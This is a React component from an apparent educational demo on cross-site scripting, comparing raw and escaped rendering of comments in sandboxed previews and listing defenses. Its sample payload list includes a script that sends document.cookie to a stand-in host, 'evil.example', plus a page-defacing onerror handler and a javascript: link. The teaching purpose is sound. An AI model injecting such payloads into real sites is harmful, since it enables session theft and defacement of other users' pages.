import { useState } from 'react'
import { useApi } from '../api.js'

const PAYLOADS = [
  'Great post, thanks!',
  '<b>Bold</b> and <i>italic</i> claims',
  '<img src=x onerror="document.body.innerHTML=\'<h1>Hacked 💀</h1>\'">',
  '<script>fetch("https://evil.example/?c="+document.cookie)</script>',
  '<a href="javascript:alert(1)">Click for a prize</a>',
]

// The preview iframes are sandboxed WITHOUT allow-scripts, so nothing actually runs.
const frame = body => `<!doctype html><body style="font-family:sans-serif;padding:8px;margin:0">
<div style="color:#888;font-size:12px">Comments</div>${body}</body>`

export default function Xss() {
  const [comment, setComment] = useState(PAYLOADS[2])
  const { data, error } = useApi('/xss', { comment }, 150)

  return (
    <>
      <div className="card">
        <h3><span className="num">1</span>Post a comment</h3>
        <p className="explain">
          XSS happens when a site puts user input into a page <b>as HTML</b>. The attacker's code then runs in
          <b> other visitors' browsers</b>, with access to their session cookies, the page content and anything they type.
        </p>
        <textarea rows={3} value={comment} onChange={e => setComment(e.target.value)} />
        <div className="chips" style={{ marginTop: 10 }}>
          {PAYLOADS.map((x, i) => <button key={i} className={`btn ${/on\w+=|script|javascript:/i.test(x) ? 'danger' : ''}`} onClick={() => setComment(x)}>{x.length > 32 ? x.slice(0, 32) + '…' : x}</button>)}
        </div>
      </div>

      {data && (
        <div className="grid-2">
          <div className="card">
            <h3 className="bad">⚠ Inserted as raw HTML</h3>
            <div className="query" style={{ fontSize: 12 }}>{data.unsafeHtml}</div>
            {data.findings.length > 0 && (
              <ul style={{ paddingLeft: 18, fontSize: 13 }}>
                {data.findings.map(f => <li key={f} className="bad">{f}</li>)}
              </ul>
            )}
            <div className="muted" style={{ fontSize: 12, margin: '8px 0 4px' }}>What the browser parses (scripts disabled in this preview):</div>
            <iframe className="render" sandbox="" srcDoc={frame(data.unsafeHtml)} title="unsafe" />
          </div>
          <div className="card">
            <h3 className="ok">✓ HTML-escaped</h3>
            <div className="query" style={{ fontSize: 12 }}>{data.escapedHtml}</div>
            <p className="muted" style={{ fontSize: 13 }}>
              <span className="mono">&lt;</span> becomes <span className="mono">&amp;lt;</span>, quotes become
              <span className="mono"> &amp;quot;</span>… The browser shows the characters instead of running them.
            </p>
            <div className="muted" style={{ fontSize: 12, margin: '8px 0 4px' }}>What the browser shows:</div>
            <iframe className="render" sandbox="" srcDoc={frame(data.escapedHtml)} title="safe" />
          </div>
        </div>
      )}

      <div className="card">
        <h3>Defenses</h3>
        <p className="explain" style={{ marginBottom: 0 }}>
          <b>1. Escape output</b> for the context it lands in (React does this automatically for <span className="mono">{'{text}'}</span>;
          avoid <span className="mono">dangerouslySetInnerHTML</span>). <b>2. Sanitize</b> if you must allow HTML (e.g. DOMPurify).
          <b> 3. Content-Security-Policy</b> headers block inline scripts. <b>4. HttpOnly cookies</b> keep session tokens out of reach of JavaScript.
        </p>
      </div>
      {error && <div className="error">{error}</div>}
    </>
  )
}
